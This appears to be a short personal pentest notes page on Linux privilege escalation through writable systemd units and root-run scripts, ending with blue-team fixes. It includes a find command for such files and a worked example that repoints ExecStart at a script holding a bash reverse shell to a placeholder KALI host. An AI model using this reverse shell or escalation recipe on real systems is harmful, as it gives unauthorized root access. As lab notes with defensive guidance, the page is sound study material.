# Writable Services, Units & Scripts

A file that runs as root — a systemd unit, a sudo-invoked app, a service script — but that
I can write. ~6 boxes.

## Find writable root-run files

```bash
find / -writable -type f 2>/dev/null | grep -E 'systemd|init.d|\.service|\.timer'
ls -la /etc/systemd/system/*.service
```

## Writable systemd unit (my cleanest win)

A root-owned `.service` was user-writable, and restricted sudo let me reload + restart it —
so I repointed `ExecStart` at my script. This worked *even though direct shells were
blacklisted in sudo*:

```bash
# edit the writable unit:
#   ExecStart=/tmp/x.sh
cat > /tmp/x.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/KALI/PORT 0>&1
EOF
chmod +x /tmp/x.sh
sudo systemctl daemon-reload && sudo systemctl restart the-unit
```

Writable sudo-run apps (a Flask app, a Ruby script, a `Makefile` via `sudo make install`)
fall the same way — see [sudo misconfiguration](sudo-misconfiguration.md). Writable
*scheduled* scripts → [cron & scheduled tasks](cron-scheduled-tasks.md).

## Root cause & fix

Root-executed files writable by a lower-privileged user, often paired with a sudo
reload/restart right.

**Fix (blue team):** unit files and root-run scripts `root:root`, non-writable by others;
never let a user both edit a service target *and* restart it; FIM on
`/etc/systemd/system` and service scripts.

*— boaz*
